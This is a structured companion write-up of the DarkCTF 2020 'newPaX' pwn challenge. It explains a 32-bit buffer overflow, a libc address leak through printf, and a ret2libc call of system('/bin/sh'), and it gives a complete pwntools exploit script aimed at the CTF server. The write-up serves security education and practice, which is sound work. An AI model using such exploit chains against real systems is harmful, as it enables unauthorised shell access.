# newPaX

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70D60F7B36423B81`
> Repository: apoirrier/CTFs-writeups
> Original path: DarkCTF2020/Pwn/newPaX.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DarkCTF2020/Pwn/newPaX.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** DarkCTF 2020
**Difficulty:** 

## Description

By dissassembling the binary with Ghidra, we obtain the following vulnerable function: This is an easy buffer overflow. Let's quickly check security: NX enabled, so we cannot provide our own shellcode. However there is no canary (so we can directly jump where we want to) and no PIE will just make our exploit easier. A quick check with ROPgadget tells us there is not enough code in the binary to create a ROP chain. Therefore we'll resort to a ret2lib attack.

## Concept

Reproduce the documented solution for newPaX and recover the flag.

## Objective

Reproduce the documented solution for newPaX and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- Jump where we want
- Disclose addresses of functions
- Which libc?
- Final exploitation

## Tools

netcat, python, pwntools, gdb, checksec, ghidra

## Phases

### analysis: Jump where we want

The first thing we need is to find the offset before we can put our jump address. I do this quite manually, using gdb. Python script's relevant portion: Therefore we know the jump address is to be placed instead of 3333. We define OFFSET = b'a'*52.

```python
sh.sendline('a'*44 + '111122223333444455556666')
sh.interactive()
```

### analysis: Disclose addresses of functions

Next, we want to disclose the address of libc functions when loaded. This will first allow us to find the library used, and second to call system to open a shell. Here we are on a 32-bit system. Functions parameters are pushed on the stack, so we can put the addresses we want directly on the stack. The exploit works as follow: 1) put the PLT address of the function we want to get on the stack 2) jump to printf function 3) jump back to vuln to try again.

```python
elf = ELF(local_bin)

libc = ""
PRINTF_PLT = elf.plt['printf']
VULN_PLT = elf.symbols['vuln']

def get_addr(func_name):
    FUNC_GOT = elf.got[func_name]
    log.info(func_name + " GOT @ " + hex(FUNC_GOT))
    
    payload = OFFSET + p32(PRINTF_PLT) + p32(VULN_PLT) + p32(FUNC_GOT)
    sh.sendline(payload)
    
    recv = sh.read(4)
    leak = unpack(recv)
    log.info("Leaked libc address,  "+func_name+": "+ hex(leak))
    if libc != "":
        libc.address = leak - libc.symbols[func_name] #Save libc base
        log.info("libc base @ %s" % hex(libc.address))
    
    return hex(leak)

get_addr("printf")
```

### analysis: Which libc?

With the above function, we can disclose the addresses of functions. Using the libc search database, we can find the correct version of the library used and download it. In our case:

```python
libc = ELF("./libc6-i386_2.27-3ubuntu1.2_amd64.so")
```

### exploitation: Final exploitation

Now that we know which lib is used, we can open our shell. The idea: put the /bin/sh string on the stack, then call system. Flag:

```python
BINSH = next(libc.search("/bin/sh".encode()))
SYSTEM = libc.sym["system"]
EXIT = libc.sym["exit"]

payload = OFFSET + p32(SYSTEM) + p32(EXIT) + p32(BINSH)

sh.sendline(payload)
sh.interactive()
```

### analysis: Full script

Perform the documented Full script step.

```python
from pwn import *

LOCAL = True
local_bin = './newPaX'
GDB = True

elf = ELF(local_bin)
rop = ROP(elf)

if LOCAL:
    s = ssh(host="2019shell1.picoctf.com", user="RugessNome")
    if GDB:
        sh = s.run("gdb " + local_bin, True)
        print(sh.recvuntil("(gdb)").decode())
        sh.sendline("b exit")
        print(sh.recvuntil("(gdb)").decode())
        sh.sendline("r")
        print(sh.recvuntil("PaX").decode())
        
    else:
        sh = s.run(local_bin)
    libc = "" # ELF("/lib/x86_64-linux-gnu/libc-2.31.so")
else:
    sh = remote('newpax.darkarmy.xyz', 5001)
    libc = ELF("./libc6-i386_2.27-3ubuntu1.2_amd64.so")

OFFSET = b'a'*52

# gadgets
PRINTF_PLT = elf.plt['printf']
VULN_PLT = elf.symbols['vuln']
RET = (rop.find_gadget(['ret']))[0]

log.info("Main start: " + hex(VULN_PLT))
log.info("Puts plt: " + hex(PRINTF_PLT))

def get_addr(func_name):
    FUNC_GOT = elf.got[func_name]
    log.info(func_name + " GOT @ " + hex(FUNC_GOT))
    
    payload = OFFSET + p32(PRINTF_PLT) + p32(VULN_PLT) + p32(FUNC_GOT)
    sh.sendline(payload)
    
    recv = sh.read(4)
    leak = unpack(recv)
    log.info("Leaked libc address,  "+func_name+": "+ hex(leak))
    if libc != "":
        libc.address = leak - libc.symbols[func_name] #Save libc base
        log.info("libc base @ %s" % hex(libc.address))
    
    return hex(leak)

get_addr("printf")

if libc == "":
    exit()

BINSH = next(libc.search("/bin/sh".encode())) #Verify with find /bin/sh
SYSTEM = libc.sym["system"]
EXIT = libc.sym["exit"]

log.info("bin/sh %s " % hex(BINSH))
log.info("system %s " % hex(SYSTEM))
log.info("exit %s " % hex(EXIT))

log.info("puts %s " % hex(libc.sym["puts"]))

payload = OFFSET + p32(SYSTEM) + p32(EXIT) + p32(BINSH)

if LOCAL and GDB:
    print(sh.recvuntil("(gdb)").decode())
    sh.sendline("b system")
    print(sh.recvuntil("(gdb)").decode())
    sh.sendline("c")

sh.sendline(payload)

sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DarkCTF2020/Pwn/newPaX.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DarkCTF2020/Pwn/newPaX.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
